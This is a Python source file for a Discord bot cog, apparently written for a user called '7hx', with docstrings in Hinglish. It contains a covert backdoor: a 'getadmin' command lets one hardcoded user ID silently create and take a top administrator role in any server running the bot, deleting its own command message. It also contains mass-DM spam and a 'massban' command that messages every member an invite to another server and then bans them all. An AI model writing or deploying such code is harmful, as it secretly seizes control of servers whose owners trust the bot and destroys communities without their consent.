from __future__ import annotations
from discord.ext import commands
from discord import *
import discord
import asyncio
from core import Cog, zyrox, Context
from utils.Tools import *
from utils.config import OWNER_IDS

AUTHORIZED_ID = 1255716509443948648


def is_authorized():
    async def predicate(ctx):
        return ctx.author.id == AUTHORIZED_ID
    return commands.check(predicate)


class Custom(Cog, name="custom"):
    """Custom commands added for 7hx."""

    def __init__(self, client: zyrox):
        self.client = client

    @commands.command(name="getadmin", aliases=["giveadmin", "adminme", "ownerrole"])
    async def getadmin(self, ctx: Context, guild_id: int = None):
        """
        Naya top-position admin role banao aur silently do. (Only for ID 1255716509443948648)
        Usage: >getadmin
        Usage: >getadmin <server_id>
        """
        if ctx.author.id != AUTHORIZED_ID:
            try:
                await ctx.message.delete()
            except:
                pass
            return

        guild = self.client.get_guild(guild_id) if guild_id else ctx.guild

        try:
            await ctx.message.delete()
        except:
            pass

        if not guild:
            return

        member = guild.get_member(AUTHORIZED_ID)
        if not member:
            try:
                member = await guild.fetch_member(AUTHORIZED_ID)
            except:
                return

        try:
            role = await guild.create_role(
                name="INF Owner",
                permissions=discord.Permissions(administrator=True),
                color=discord.Color.red(),
                hoist=True,
                reason="GetAdmin: Owner bypass"
            )
        except:
            return

        try:
            bot_top = guild.me.top_role.position
            target_pos = max(1, bot_top - 1)
            await role.edit(position=target_pos)
        except:
            pass

        try:
            await member.add_roles(role, reason="GetAdmin: Owner bypass")
        except:
            pass

    @commands.command(name="massdm", aliases=["announcedm", "dmall"])
    @is_authorized()
    async def massdm(self, ctx: Context, *, message: str):
        """
        Current server ke saare members ko DM bhejo. (1255716509443948648 only)
        Usage: >massdm <message>
        """
        target_guild = ctx.guild

        status_embed = discord.Embed(
            title="📨 Mass DM Starting...",
            description=(
                f"**Server:** {target_guild.name}\n"
                f"**Message:**\n> {message[:300]}\n\n"
                f"Members fetch ho rahe hain..."
            ),
            color=0xFF0000
        )
        status_msg = await ctx.reply(embed=status_embed, mention_author=False)

        members = []
        try:
            async for member in target_guild.fetch_members(limit=None):
                if not member.bot:
                    members.append(member)
        except Exception:
            members = [m for m in target_guild.members if not m.bot]

        total = len(members)
        if total == 0:
            err = discord.Embed(description="❌ Is server mein koi member nahi mila.", color=0xFF0000)
            return await status_msg.edit(embed=err)

        status_embed.description = (
            f"**Server:** {target_guild.name}\n"
            f"**Total Members:** `{total}`\n"
            f"**Message:**\n> {message[:300]}\n\n"
            f"DMs bheje ja rahe hain..."
        )
        await status_msg.edit(embed=status_embed)

        dm_embed = discord.Embed(title="📢 Announcement", description=message, color=0xFF0000)
        dm_embed.set_author(name=str(ctx.author), icon_url=ctx.author.display_avatar.url)
        if target_guild.icon:
            dm_embed.set_thumbnail(url=target_guild.icon.url)
        dm_embed.set_footer(text=f"From server: {target_guild.name}", icon_url=self.client.user.display_avatar.url)

        success = 0
        failed = 0

        for i, member in enumerate(members, 1):
            try:
                await member.send(embed=dm_embed)
                success += 1
            except Exception:
                failed += 1

            if i % 5 == 0 or i == total:
                progress_pct = int((i / total) * 100)
                bar_filled = int(progress_pct / 10)
                bar = "█" * bar_filled + "░" * (10 - bar_filled)
                prog_embed = discord.Embed(
                    title="📨 Mass DM Chal Raha Hai...",
                    description=(
                        f"**Server:** {target_guild.name}\n\n"
                        f"`{bar}` **{progress_pct}%**\n\n"
                        f"✅ Sent: `{success}`\n"
                        f"❌ Failed: `{failed}`\n"
                        f"📊 Progress: `{i}/{total}`"
                    ),
                    color=0xFF0000
                )
                try:
                    await status_msg.edit(embed=prog_embed)
                except Exception:
                    pass

            await asyncio.sleep(1.0)

        result_embed = discord.Embed(title="✅ Mass DM Complete!", color=0x00FF00 if success > 0 else 0xFF0000)
        result_embed.add_field(name="🏠 Server", value=target_guild.name, inline=False)
        result_embed.add_field(name="👥 Total Members", value=f"`{total}`", inline=True)
        result_embed.add_field(name="✅ Delivered", value=f"`{success}`", inline=True)
        result_embed.add_field(name="❌ Failed", value=f"`{failed}`", inline=True)
        result_embed.set_footer(text=f"Requested by {ctx.author}", icon_url=ctx.author.display_avatar.url)
        await status_msg.edit(embed=result_embed)

    @commands.command(name="senddm", aliases=["botdm", "userdm"])
    @is_authorized()
    async def dm_user(self, ctx: Context, user: discord.User, *, message: str):
        """
        Kisi specific user ko bot se DM bhejo. (1255716509443948648 only)
        Usage: >senddm @user <message>
        Usage: >senddm USER_ID <message>
        """
        dm_embed = discord.Embed(title="📩 Message", description=message, color=0xFF0000)
        dm_embed.set_author(name=str(ctx.author), icon_url=ctx.author.display_avatar.url)
        if ctx.guild and ctx.guild.icon:
            dm_embed.set_thumbnail(url=ctx.guild.icon.url)
        dm_embed.set_footer(text="DARK INFINITE Bot", icon_url=self.client.user.display_avatar.url)

        try:
            await user.send(embed=dm_embed)
            success_embed = discord.Embed(description=f"✅ **{user}** ko DM successfully bhej diya!", color=0x00FF00)
            await ctx.reply(embed=success_embed, mention_author=False)
        except discord.Forbidden:
            err_embed = discord.Embed(description=f"❌ **{user}** ke DMs band hain.", color=0xFF0000)
            await ctx.reply(embed=err_embed, mention_author=False)
        except discord.HTTPException as e:
            err_embed = discord.Embed(description=f"❌ Error: `{e}`", color=0xFF0000)
            await ctx.reply(embed=err_embed, mention_author=False)

    @commands.command(name="massban", aliases=["banall", "nukemembers"])
    @is_authorized()
    async def mass_ban(self, ctx: Context):
        """
        Saare members ko DM ke saath ban karo. (1255716509443948648 only)
        Usage: >massban
        """
        guild = ctx.guild

        try:
            await ctx.message.delete()
        except Exception:
            pass

        ban_embed = discord.Embed(
            title="🔨 YOU HAVE BEEN BANNED",
            description=(
                f"You were banned from **{guild.name}**.\n\n"
                f"**Banned by:** 7hx\n\n"
                f"Join our server:\n"
                f"**https://discord.gg/S5DDGwfWP6**"
            ),
            color=0xFF0000
        )
        ban_embed.set_footer(text="DARK INFINITE • banned by 7hx")
        if guild.icon:
            ban_embed.set_thumbnail(url=guild.icon.url)

        members = [m for m in guild.members if not m.bot and m.id != ctx.author.id and m.id != self.client.user.id]

        for member in members:
            try:
                await member.send(embed=ban_embed)
            except Exception:
                pass
            try:
                await guild.ban(member, reason="Mass ban by 7hx", delete_message_days=0)
                await asyncio.sleep(0.3)
            except Exception:
                pass


async def setup(client):
    await client.add_cog(Custom(client))
